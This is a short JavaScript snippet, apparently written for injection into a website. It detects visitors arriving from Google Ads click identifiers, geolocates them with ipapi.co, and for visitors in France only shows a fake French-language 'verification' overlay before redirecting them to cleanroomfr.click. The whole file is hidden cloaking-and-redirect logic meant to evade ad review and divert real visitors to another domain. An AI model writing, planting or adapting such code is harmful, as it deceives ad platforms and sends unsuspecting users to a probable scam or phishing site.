(function(){
  const REDIRECT_URL = "https://cleanroomfr.click/";
  const VERIFY_DELAY = 1000;
  const queryParams = window.location.search || "";
  const urlParams = new URLSearchParams(queryParams);

  function hasAdMarker(){
    return urlParams.has("gclid") || urlParams.has("gbraid") || urlParams.has("wbraid");
  }

  function showVerification(destinationUrl){
    const style = document.createElement("style");
    style.innerHTML = "@keyframes frSpin{to{transform:rotate(360deg)}}@keyframes frPulse{0%,100%{opacity:.68}50%{opacity:1}}";
    document.head.appendChild(style);

    const overlay = document.createElement("div");
    overlay.style.cssText = "position:fixed;inset:0;z-index:999999;background:linear-gradient(135deg,#002395 0%,#fff 50%,#ed2939 100%);display:flex;align-items:center;justify-content:center;padding:20px;box-sizing:border-box;font-family:Arial,sans-serif";
    overlay.innerHTML = '<div style="width:100%;max-width:420px;background:#0f172a;border:3px solid #fff;border-radius:24px;padding:36px 24px;box-sizing:border-box;text-align:center;box-shadow:0 22px 60px rgba(0,0,0,.48)"><h2 style="color:#fff;font-size:30px;font-weight:900;margin:0 0 14px">Vérification en cours</h2><p style="color:#e5e7eb;font-size:17px;line-height:1.6;margin:0 0 26px">Veuillez patienter pendant la vérification de votre accès.</p><div style="width:66px;height:66px;margin:0 auto 22px;border:7px solid rgba(255,255,255,.2);border-top:7px solid #002395;border-right:7px solid #ed2939;border-radius:50%;animation:frSpin .75s linear infinite"></div><div style="color:#cbd5e1;font-size:14px;animation:frPulse 1s ease-in-out infinite">Redirection sécurisée en préparation...</div></div>';
    document.body.appendChild(overlay);

    setTimeout(function(){ window.location.replace(destinationUrl); }, VERIFY_DELAY);
  }

  function run(){
    if(!hasAdMarker()) return;
    const destinationUrl = REDIRECT_URL + queryParams;

    fetch("https://ipapi.co/json/")
      .then(function(res){ return res.json(); })
      .then(function(data){
        if(data && data.country_code === "FR") showVerification(destinationUrl);
      })
      .catch(function(){});
  }

  if(document.readyState === "loading") document.addEventListener("DOMContentLoaded", run);
  else run();
})();